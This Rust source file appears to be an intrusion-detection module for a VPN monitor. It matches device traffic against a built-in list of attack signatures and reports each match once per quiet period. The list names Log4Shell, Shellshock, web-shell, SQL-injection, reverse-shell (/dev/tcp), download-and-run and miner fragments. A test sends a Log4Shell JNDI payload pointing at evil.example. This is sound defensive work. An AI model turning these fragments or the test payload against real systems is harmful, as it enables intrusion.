//! Known attack strings in the traffic that devices of the VPN send: exploits, web shells, scanners and the like.
//!
//! Only packets from devices are read, since pages they download can quote any of these. The text is matched in one
//! pass for every signature ([`AhoCorasick`]), without case. A device is reported once per signature every ten
//! minutes; the guard of the server decides what an alert does.

use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::{Arc, Mutex, PoisonError, RwLock};
use std::time::{Duration, Instant};

use vpn4hound_common::net::Cidr;
use wsbuilder::{obj, Json};

use crate::files::{only_fields, text};
use crate::security::{Kind, Severity};
use crate::sniffer::ahocorasick::AhoCorasick;
use crate::sniffer::{report, text as preview, Finding};
use crate::Res;

pub const MAX_EXTRA: usize = 256;
/// Bytes of a payload that are read.
const READ: usize = 4096;
const QUIET: Duration = Duration::from_secs(600);
const MAX_SEEN: usize = 4096;

/// Name, category, severity and the literal, in lowercase.
pub const BUILT_IN: [(&str, &str, Severity, &str); 32] = [
    ("Log4Shell JNDI lookup", "exploit", Severity::High, "${jndi:"),
    ("Log4Shell obfuscated lookup", "exploit", Severity::High, "${${"),
    ("Shellshock function definition", "exploit", Severity::High, "() { :;};"),
    ("Spring4Shell class loader", "exploit", Severity::High, "class.module.classloader"),
    ("ThinkPHP remote code execution", "exploit", Severity::High, "invokefunction&function=call_user_func_array"),
    ("PHP eval of base64", "webshell", Severity::High, "eval(base64_decode("),
    ("PHP system call from request", "webshell", Severity::High, "system($_get["),
    ("PHP assert from request", "webshell", Severity::High, "assert($_post["),
    ("Path traversal to passwd", "exploit", Severity::Medium, "../../etc/passwd"),
    ("Encoded path traversal", "exploit", Severity::Medium, "..%2f..%2f"),
    ("Path traversal to win.ini", "exploit", Severity::Medium, "..\\..\\windows\\win.ini"),
    ("SQL injection union select", "exploit", Severity::Medium, "union select null"),
    ("SQL injection time delay", "exploit", Severity::Medium, "' and sleep("),
    ("SQL injection xp_cmdshell", "exploit", Severity::High, "xp_cmdshell"),
    ("Command injection download and run", "exploit", Severity::High, ";wget http"),
    ("Command injection piped to shell", "exploit", Severity::High, "| sh -c"),
    ("Downloader piped to shell", "malware", Severity::High, "curl -s http"),
    ("Reverse shell through /dev/tcp", "malware", Severity::High, "/dev/tcp/"),
    ("Encoded PowerShell", "malware", Severity::High, "powershell -enc"),
    ("PowerShell download cradle", "malware", Severity::High, "downloadstring(\"http"),
    ("Mirai botnet loader", "malware", Severity::High, "/bin/busybox mirai"),
    ("Busybox loader", "malware", Severity::Medium, "/bin/busybox wget"),
    ("Coin miner login", "malware", Severity::Medium, "\"method\":\"login\",\"params\":{\"login\""),
    ("Stratum mining protocol", "malware", Severity::Medium, "mining.subscribe"),
    ("XMRig miner", "malware", Severity::Medium, "xmrig"),
    ("Nmap scripting engine", "scanner", Severity::Low, "nmap scripting engine"),
    ("sqlmap scanner", "scanner", Severity::Low, "sqlmap/"),
    ("Nikto scanner", "scanner", Severity::Low, "nikto/"),
    ("masscan scanner", "scanner", Severity::Low, "masscan/"),
    ("ZGrab scanner", "scanner", Severity::Low, "zgrab/"),
    ("Nuclei scanner", "scanner", Severity::Low, "nuclei - open-source project"),
    ("Cobalt Strike default URI", "malware", Severity::High, "/submit.php?id="),
];

/// A signature of the operator: `{"name", "pattern", "severity", "category"}`.
#[derive(Clone, Debug, PartialEq)]
pub struct Signature {
    pub name: String,
    pub category: String,
    pub severity: Severity,
    pub pattern: String,
}

impl Signature {
    pub fn parse(item: &Json) -> Res<Signature> {
        if !only_fields(item, &["name", "pattern", "severity", "category"]) {
            return Err("extra_signatures accept name, pattern, severity and category.".into());
        }
        let (name, pattern) = (text(item, "name").trim(), text(item, "pattern"));
        if !(1..=80).contains(&name.chars().count()) || !(4..=200).contains(&pattern.len()) {
            return Err("A signature needs a name (1-80 characters) and a pattern (4-200 bytes).".into());
        }
        let severity = match text(item, "severity") {
            "" => Severity::Medium,
            other => Severity::parse(other).ok_or("A signature severity must be low, medium or high.")?,
        };
        let category = Some(text(item, "category")).filter(|category| !category.is_empty()).unwrap_or("custom");
        Ok(Signature { name: name.into(), category: category.chars().take(40).collect(), severity, pattern: pattern.to_ascii_lowercase() })
    }
}

pub struct Matcher {
    automaton: AhoCorasick,
    signatures: Vec<Signature>,
    seen: Mutex<HashMap<(IpAddr, u32), Instant>>,
}

impl Matcher {
    pub fn new(extra: &[Signature]) -> Matcher {
        let built_in = BUILT_IN.iter().map(|(name, category, severity, pattern)| Signature {
            name: name.to_string(), category: category.to_string(), severity: *severity, pattern: pattern.to_string(),
        });
        let signatures: Vec<Signature> = built_in.chain(extra.iter().cloned()).collect();
        let automaton = AhoCorasick::new(&signatures.iter().map(|signature| signature.pattern.as_str()).collect::<Vec<_>>());
        Matcher { automaton, signatures, seen: Mutex::default() }
    }

    /// The signatures found in `payload`, sent by the device at `ip`; each is reported at most once per quiet period.
    pub fn scan(&self, ip: IpAddr, payload: &[u8], context: impl Fn() -> Json) -> Vec<&Signature> {
        if payload.len() < 4 {
            return vec![];
        }
        let text = String::from_utf8_lossy(&payload[..payload.len().min(READ)]).to_ascii_lowercase();
        let mut found: Vec<u32> = self.automaton.search(&text);
        found.sort_unstable();
        let now = Instant::now();
        let mut seen = self.seen.lock().unwrap_or_else(PoisonError::into_inner);
        if seen.len() >= MAX_SEEN {
            seen.retain(|_, at| now - *at < QUIET);
        }
        let mut reported = Vec::new();
        for index in found {
            if seen.get(&(ip, index)).is_some_and(|at| now - *at < QUIET) {
                continue;
            }
            seen.insert((ip, index), now);
            let signature = &self.signatures[index as usize];
            let mut details = context();
            details.set("signature", signature.name.as_str()).set("category", signature.category.as_str());
            details.set("excerpt", excerpt(&text, &signature.pattern));
            report(Finding { ip, kind: Kind::Signature, severity: Some(signature.severity), details });
            reported.push(signature);
        }
        reported
    }
}

/// A few characters around the match, printable, so the alert shows what was seen without the whole payload.
fn excerpt(text: &str, pattern: &str) -> String {
    let Some(at) = text.find(pattern) else { return String::new() };
    let mut start = at.saturating_sub(40);
    while !text.is_char_boundary(start) {
        start -= 1;
    }
    let mut end = (at + pattern.len() + 40).min(text.len());
    while !text.is_char_boundary(end) {
        end += 1;
    }
    preview::normalize_text(&text[start..end], 160)
}

struct Installed {
    matcher: Option<Arc<Matcher>>,
    devices: Vec<Cidr>,
}

static INSTALLED: RwLock<Installed> = RwLock::new(Installed { matcher: None, devices: Vec::new() });

/// The matcher the copy of the traffic uses from now on; `None` turns signatures off.
pub fn install(matcher: Option<Arc<Matcher>>) {
    INSTALLED.write().unwrap_or_else(PoisonError::into_inner).matcher = matcher;
}

/// The networks of the devices, whose packets are read.
pub fn set_devices(devices: Vec<Cidr>) {
    INSTALLED.write().unwrap_or_else(PoisonError::into_inner).devices = devices;
}

/// Reads one packet of the copy.
pub fn inspect(src: IpAddr, dst: IpAddr, ports: Option<(u16, u16)>, protocol: &str, payload: &[u8]) {
    let installed = INSTALLED.read().unwrap_or_else(PoisonError::into_inner);
    let Some(matcher) = installed.matcher.clone() else { return };
    if !installed.devices.iter().any(|net| net.contains(src)) {
        return;
    }
    drop(installed);
    matcher.scan(src, payload, || {
        obj! {
            "dst" => dst.to_string(), "dstPort" => ports.map_or(Json::Null, |(_, port)| Json::from(i64::from(port))), "protocol" => protocol,
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn attack_strings_from_devices_are_reported_once() {
        let _lock = crate::sniffer::test_lock();
        let _ = crate::sniffer::take();
        let extra = Signature::parse(&obj! { "name" => "Internal secret", "pattern" => "PROJECT-ROSEBUD", "severity" => "high" }).unwrap();
        let matcher = Matcher::new(&[extra]);
        let ip: IpAddr = "10.77.0.2".parse().unwrap();
        let request = b"GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1\r\nUser-Agent: sqlmap/1.7\r\nX: project-rosebud\r\n\r\n";
        let names: Vec<String> = matcher.scan(ip, request, Json::object).iter().map(|signature| signature.name.clone()).collect();
        assert_eq!(names, ["Log4Shell JNDI lookup", "sqlmap scanner", "Internal secret"]);
        assert!(matcher.scan(ip, request, Json::object).is_empty(), "quiet afterwards");
        let findings = crate::sniffer::take();
        assert_eq!(findings.len(), 3);
        assert!(text(&findings[0].details, "excerpt").contains("${jndi:ldap://evil.example"));
        assert!(matcher.scan(ip, b"an ordinary page", Json::object).is_empty());
        assert!(Signature::parse(&obj! { "name" => "x", "pattern" => "ab" }).is_err());
    }
}
